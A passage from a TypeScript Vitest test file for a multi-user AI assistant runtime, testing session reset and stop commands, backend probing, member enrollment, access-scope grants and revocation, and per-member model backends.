    const intake = runtime.memberIntake(f.member);
    intake.acceptOwnerMessage({
      id: 'fixture:member-running',
      channelKey: 'fixture',
      occurredAt: 4,
      text: 'member running',
    });
    await vi.waitFor(() => expect(memberTurns()).toBe(1), { timeout: 5_000 });
    expect(runtime.turnRunning(dm)).toBe(true);
    expect(runtime.turnRunning(room)).toBe(false);
    expect(await runtime.startOver(dm)).toBe('busy');
    expect(await runtime.startOver(room)).toBe('busy');
    // A message sent meanwhile queues behind the running turn (waiting-input.test.ts covers the
    // mailbox side of busy).
    intake.acceptOwnerMessage({
      id: 'fixture:member-waiting',
      channelKey: 'fixture',
      occurredAt: 5,
      text: 'member waiting',
    });
    f.blockMember(undefined);
    releaseMember();
    await vi.waitFor(() => expect(intake.isPending!('fixture:member-waiting')).toBe(false), {
      timeout: 5_000,
    });
    expect(f.pool.peekSession(dmKey).sessionId).toBeDefined();
    runtime.memberIntake(f.member, '-7001');
    f.pool.getSession(roomKey);
    f.pool.releaseSession(roomKey);
    // A DM reset takes the member's group conversations with it.
    expect(await runtime.startOver(dm)).toBe('started_over');
    expect(f.pool.peekSession(dmKey).sessionId).toBeUndefined();
    expect(f.pool.peekSession(roomKey).sessionId).toBeUndefined();
    // The common session has its own chain: a running common turn makes only it busy.
    let releaseOwner!: () => void;
    f.blockOwner(new Promise<void>((resolve) => (releaseOwner = resolve)));
    runtime.intake.acceptOwnerMessage({
      id: 'fixture:owner-running',
      channelKey: 'fixture',
      occurredAt: 6,
      text: 'owner running',
    });
    await vi.waitFor(() => expect(runtime.turnRunning({ kind: 'common' })).toBe(true), {
      timeout: 5_000,
    });
    expect(await runtime.startOver({ kind: 'common' })).toBe('busy');
    releaseOwner();
    await vi.waitFor(() => expect(runtime.intake.isPending!('fixture:owner-running')).toBe(false));
    expect(f.pool.peekSession('owner:runtime').sessionId).toBeDefined();
    // The common turn's own follow-up work (its record order) keeps the common session busy.
    await vi.waitFor(
      async () => expect(await runtime.startOver({ kind: 'common' })).toBe('started_over'),
      { timeout: 5_000 }
    );
    expect(f.pool.peekSession('owner:runtime').sessionId).toBeUndefined();
    // A member enrolled after boot is served first, so their conversation exists to start over.
    const enrolled = createPrincipalRepository(runtime.database.adapter).registerMember({
      connector: 'telegram',
      namespace: 'private',
      externalId: 'fixture-enrolled-new',
      now: 7,
    });
    expect(runtime.runtime.servesPrincipal(enrolled)).toBe(false);
    expect(await runtime.startOver({ kind: 'member', principalId: enrolled })).toBe('started_over');
    expect(runtime.runtime.servesPrincipal(enrolled)).toBe(true);
  } finally {
    await runtime.stop();
  }
});

it('stops the turn running in a conversation and keeps its session (/stop)', async () => {
  const f = await fixture('claude');
  const runtime = await createOwnerRuntime(f.options);
  try {
    const dm = { kind: 'member' as const, principalId: f.member };
    const dmKey = `member:${f.member}:runtime`;
    expect(await runtime.stopTurn(dm)).toBe('idle');
    f.blockMember(new Promise<void>(() => {}));
    const intake = runtime.memberIntake(f.member);
    intake.acceptOwnerMessage({
      id: 'fixture:member-stopped',
      channelKey: 'fixture',
      occurredAt: 4,
      text: 'long request',
    });
    // The model has the turn once it recorded it; the pool marks the session busy before that.
    await vi.waitFor(
      () => expect(f.turns.filter((turn) => turn.principal === f.member)).toHaveLength(1),
      { timeout: 5_000 }
    );
    expect(runtime.turnRunning(dm)).toBe(true);
    const sessionId = f.pool.peekSession(dmKey).sessionId;
    // The common session runs nothing; only the member's conversation is stopped.
    expect(await runtime.stopTurn({ kind: 'common' })).toBe('idle');
    expect(await runtime.stopTurn(dm)).toBe('stopped');
    // The stopped input is left uncertain, as a turn failing after dispatch is: never rerun,
    // and not pending, so the gateway tells its sender it was interrupted.
    await vi.waitFor(
      () =>
        expect(
          runtime.runtime.mailbox!.readInput('fixture:member-stopped', f.member)?.nativeDelivery
            ?.state
        ).toBe('uncertain'),
      { timeout: 5_000 }
    );
    expect(intake.isPending!('fixture:member-stopped')).toBe(false);
    expect(runtime.turnRunning(dm)).toBe(false);
    // Unlike /new, the session stays for the next message.
    expect(f.pool.peekSession(dmKey).sessionId).toBe(sessionId);
    expect(await runtime.stopTurn(dm)).toBe('idle');
    // A member not served in this process runs nothing.
    const enrolled = createPrincipalRepository(runtime.database.adapter).registerMember({
      connector: 'telegram',
      namespace: 'private',
      externalId: 'fixture-enrolled-stop',
      now: 6,
    });
    expect(await runtime.stopTurn({ kind: 'member', principalId: enrolled })).toBe('idle');
    expect(runtime.runtime.servesPrincipal(enrolled)).toBe(false);
  } finally {
    f.blockMember(undefined);
    await runtime.stop();
  }
});

it('probes the backend with one turn in a session of its own, reset afterwards', async () => {
  const f = await fixture('claude');
  const runtime = await createOwnerRuntime(f.options);
  try {
    const probed = await runtime.probeBackend();
    expect(f.turns.map((turn) => [turn.principal, turn.key])).toEqual([['owner', 'owner:probe']]);
    expect(f.turns[0].prompt).toContain('setup check of the model connection');
    // The turn has its receipt, and no conversation keeps anything of it.
    const run = runtime.database.adapter
      .prepare('SELECT status, input_refs_json FROM model_runs WHERE model_run_id = ?')
      .get(probed.modelRunId) as { status: string; input_refs_json: string };
    expect(run.status).toBe('committed');
    expect(JSON.parse(run.input_refs_json)).toMatchObject({ sessionKey: 'owner:probe' });
    expect(f.pool.peekSession('owner:probe').sessionId).toBeUndefined();
    expect(f.pool.peekSession('owner:runtime').sessionId).toBeUndefined();
  } finally {
    await runtime.stop();
  }
});

it('starts over with the DM a group conversation kept from before a restart (/new)', async () => {
  const f = await fixture('codex');
  f.options.roomChannels = ['-7001'];
  const before = await createOwnerRuntime(f.options);
  try {
    // The room's session opens, and its state stays on disk after the daemon stops.
    before.memberIntake(f.member, '-7001');
  } finally {
    await before.stop();
  }
  const runtime = await createOwnerRuntime(f.options);
  try {
    const roomKey = `member:${f.member}:room:telegram:-7001`;
    f.pool.getSession(roomKey);
    f.pool.releaseSession(roomKey);
    expect(await runtime.startOver({ kind: 'member', principalId: f.member })).toBe('started_over');
    expect(f.pool.peekSession(roomKey).sessionId).toBeUndefined();
  } finally {
    await runtime.stop();
  }
});

it('fails boot naming member_root with an active member, before starting a backend', async () => {
  const f = await fixture('codex', false);
  f.options.nativeSession = { stop: async () => {} };
  await expect(createOwnerRuntime(f.options)).rejects.toThrow('member_root');
  expect(f.natives.size).toBe(0);
  f.pool.dispose();
});

it('fails an unauthenticated member turn loudly without constructing an owner-path retry', async () => {
  const f = await fixture();
  const errors: string[] = [];
  const runtime = await createOwnerRuntime({
    ...f.options,
    onStimulusFailed: (_row, reason) => {
      errors.push(reason);
    },
  });
  try {
    f.fail();
    runtime.memberIntake(f.member).acceptOwnerMessage({
      id: 'telegram:fixture:login',
      channelKey: 'fixture',
      occurredAt: 1,
      text: 'fixture request',
    });
    await vi.waitFor(() => expect(errors.join()).toContain('Not logged in'));
    expect(f.natives.size).toBe(2);
    expect(f.turns).toHaveLength(0);
    expect(f.drivers.get(f.member)?.codexHome).toBe(memberPaths(f.root, f.member).codexHome);
  } finally {
    await runtime.stop();
    f.pool.dispose();
  }
});

it('tells delivery whether a member DM was stored in that member scope', async () => {
  const f = await fixture();
  const runtime = await createOwnerRuntime(f.options);
  try {
    const intake = runtime.memberIntake(f.member);
    const ref = 'telegram:fixture:stored';
    // A host notice for a DM interrupted before storage has no original to attach to.
    expect(intake.hasOwnerMessage?.(ref)).toBe(false);
    intake.acceptOwnerMessage({ id: ref, channelKey: 'fixture', occurredAt: 1, text: 'stored' });
    await vi.waitFor(() => expect(intake.hasOwnerMessage?.(ref)).toBe(true));
    expect(runtime.intake.hasOwnerMessage?.(ref)).toBe(false);
  } finally {
    await runtime.stop();
    f.pool.dispose();
  }
});

it('refuses to boot when a denied owner path contains member_root', async () => {
  const f = await fixture();
  // The report slot directory is denied to members; here it would cover their own workspaces.
  f.options.reportPath = join(f.root, 'report-slots.json');
  await expect(createOwnerRuntime(f.options)).rejects.toThrow(/owner data paths/);
  f.pool.dispose();
});

it('requires no root with no active members and serves a newly enrolled member only on serveMember', async () => {
  const f = await fixture('codex', false);
  const db = await openCoreDatabase({ path: f.options.databasePath });
  db.adapter.prepare("UPDATE principals SET status = 'suspended' WHERE kind = 'member'").run();
  await db.close();
  f.options.nativeSession = { stop: async () => {} };
  const withoutRoot = await createOwnerRuntime(f.options);
  expect(withoutRoot.runtime.servesPrincipal(f.member)).toBe(false);
  await withoutRoot.stop();
  f.options.memberRoot = f.root;
  const runtime = await createOwnerRuntime(f.options);
  try {
    const id = createPrincipalRepository(runtime.database.adapter).registerMember({
      connector: 'telegram',
      namespace: 'private',
      externalId: 'fixture-enrolled',
      now: 5,
    });
    expect(runtime.runtime.servesPrincipal(id)).toBe(false);
    const intake = await runtime.serveMember(id);
    expect(runtime.runtime.servesPrincipal(id)).toBe(true);
    expect(runtime.memberIntake(id)).toBe(intake);
    expect(f.drivers.get(id)?.cwd).toBe(memberPaths(f.root, id).workspaceDir);
  } finally {
    await runtime.stop();
    f.pool.dispose();
  }
});

it('lets serveMember try again after the member credential could not be written', async () => {
  const f = await fixture();
  f.options.nativeSession = { stop: async () => {} };
  const runtime = await createOwnerRuntime(f.options);
  try {
    const id = createPrincipalRepository(runtime.database.adapter).registerMember({
      connector: 'telegram',
      namespace: 'private',
      externalId: 'fixture-retry',
      now: 5,
    });
    const { credentialPath } = memberPaths(f.root, id);
    mkdirSync(credentialPath, { recursive: true });
    await expect(runtime.serveMember(id)).rejects.toThrow();
    expect(runtime.runtime.servesPrincipal(id)).toBe(false);
    rmSync(credentialPath, { recursive: true });
    await runtime.serveMember(id);
    expect(runtime.runtime.servesPrincipal(id)).toBe(true);
  } finally {
    await runtime.stop();
    f.pool.dispose();
  }
});

it('refreshes authenticated member socket authority while preserving the ownerAccess instance', async () => {
  const f = await fixture();
  const runtime = await createOwnerRuntime(f.options);
  try {
    const db = runtime.database.adapter;
    const credential = readFileSync(memberPaths(f.root, f.member).credentialPath, 'utf8').trim();
    const bound = socket.resolveAccess(credential);
    expect(bound.readScopes).toEqual([]);
    createPrincipalRepository(db).grantScope({
      targetPrincipalId: f.member,
      ownerPrincipalId: 'owner',
      scope: { kind: 'memory', scopeKind: 'project', scopeId: 'fixture-granted' },
      now: 10,
    });
    const real = runtime.surface.dispatch;
    const access: JudgmentAccess[] = [];
    vi.spyOn(runtime.surface, 'dispatch').mockImplementation((call, context) => {
      access.push(context.access);
      return real(call, context);
    });
    await socket.dispatch(
      {
        action: 'memory.checkpoint.list',
        input: { limit: 1 },
        operationId: 'fixture-socket-member',
      },
      { access: bound }
    );
    expect(access[0].readScopes).toEqual([{ kind: 'project', id: 'fixture-granted' }]);
    await socket.dispatch(
      {
        action: 'memory.checkpoint.list',
        input: { limit: 1 },
        operationId: 'fixture-socket-owner',
      },
      { access: runtime.surface.ownerAccess }
    );
    expect(access[1]).toBe(runtime.surface.ownerAccess);
    db.prepare("UPDATE principals SET status='suspended' WHERE principal_id=?").run(f.member);
    await expect(
      socket.dispatch({ action: 'memory.checkpoint.list', input: {} }, { access: bound })
    ).rejects.toThrow('suspended');
  } finally {
    await runtime.stop();
    f.pool.dispose();
  }
});

it('resolves grants after waiting on the shared owner chain and rejects member replay turns', async () => {
  const f = await fixture();
  const runtime = await createOwnerRuntime(f.options);
  let release!: () => void;
  f.blockOwner(
    new Promise<void>((resolve) => {
      release = resolve;
    })
  );
  try {
    const repo = createPrincipalRepository(runtime.database.adapter);
    const grant = {
      targetPrincipalId: f.member,
      ownerPrincipalId: 'owner',
      scope: { kind: 'memory' as const, scopeKind: 'project' as const, scopeId: 'fixture-queued' },
      now: 10,
    };
    repo.grantScope(grant);
    runtime.intake.acceptOwnerMessage({
      id: 'telegram:fixture:queue-owner',
      channelKey: 'fixture',
      occurredAt: 1,
      text: 'fixture owner wait',
    });
    await vi.waitFor(() => expect(f.turns).toHaveLength(1));
    runtime.memberIntake(f.member).acceptOwnerMessage({
      id: 'telegram:fixture:queue-member',
      channelKey: 'fixture',
      occurredAt: 2,
      text: 'fixture queued member',
    });
    repo.revokeScope({ ...grant, now: 11 });
    release();
    await vi.waitFor(() => expect(f.turns).toHaveLength(2));
    expect((f.turns[1].context as { access: JudgmentAccess }).access.readScopes).toEqual([]);
    const errors: string[] = [];
    // Member producer kinds are bounded by its own role; a replay must not acquire owner instructions.
    runtime.memberIntake(f.member).accept({
      id: 'fixture-member-replay',
      kind: 'source_delta',
      principalId: f.member,
      channelKey: 'fixture',
      occurredAt: 3,
      refs: [],
      payload: { replay: { windowEndMs: 4 } },
    });
    await vi.waitFor(() => {
      const row = runtime.runtime.mailbox!.readInput('fixture-member-replay', f.member);
      const stored = row
        ? (runtime.database.adapter
            .prepare('SELECT last_error FROM mailbox_inputs WHERE id = ?')
            .get(row.id) as { last_error: string })
        : undefined;
      errors.push(stored?.last_error ?? '');
      expect(errors.join()).toContain('Member turn does not support');
    });
    expect(f.turns).toHaveLength(2);
  } finally {
    release();
    await runtime.stop();
    f.pool.dispose();
  }
});

it.each(['claude', 'codex'] as const)(
  'keeps %s in common and room sessions while a personal session uses the other driver',
  async (common) => {
    const f = await fixture(common);
    const alternate = common === 'codex' ? 'claude' : 'codex';
    f.options.roomChannels = ['-7001'];
    f.options.memberModels = {
      [f.member]: { backend: alternate, model: 'personal-model', effort: 'high' },
    };
    const runtime = await createOwnerRuntime(f.options);
    try {
      expect(f.drivers.get('owner')).toMatchObject({ backend: common, model: 'fixture' });
      expect(f.drivers.get(f.member)).toMatchObject({
        backend: alternate,
        model: 'personal-model',
        effort: 'high',
      });
      const other = createPrincipalRepository(runtime.database.adapter).registerMember({
        connector: 'telegram',
        namespace: 'private',
        externalId: 'second-fixture',
        now: 5,
      });
      await runtime.serveMember(other);
      expect(f.drivers.get(other)).toMatchObject({ backend: common, model: 'fixture' });
      const intake = runtime.memberIntake(f.member);
      intake.acceptOwnerMessage({
        id: 'fixture:personal-model',
        channelKey: 'fixture-member',
        occurredAt: 1,
        text: 'test',
      });
      await vi.waitFor(() => expect(f.turns.some((x) => x.principal === f.member)).toBe(true), {
        timeout: 5000,
      });
      await vi.waitFor(() => expect(intake.isPending!('fixture:personal-model')).toBe(false));
      const run = runtime.database.adapter
        .prepare('SELECT model_id, model_provider FROM model_runs WHERE agent_id=?')
        .get('member-agent:' + f.member);
      expect(run).toMatchObject({ model_id: 'personal-model', model_provider: alternate });
      runtime.memberIntake(f.member, '-7001');
      expect(f.drivers.get(f.member)).toMatchObject({ backend: common, model: 'fixture' });
    } finally {
      await runtime.stop();
      f.pool.dispose();
    }
  }
);
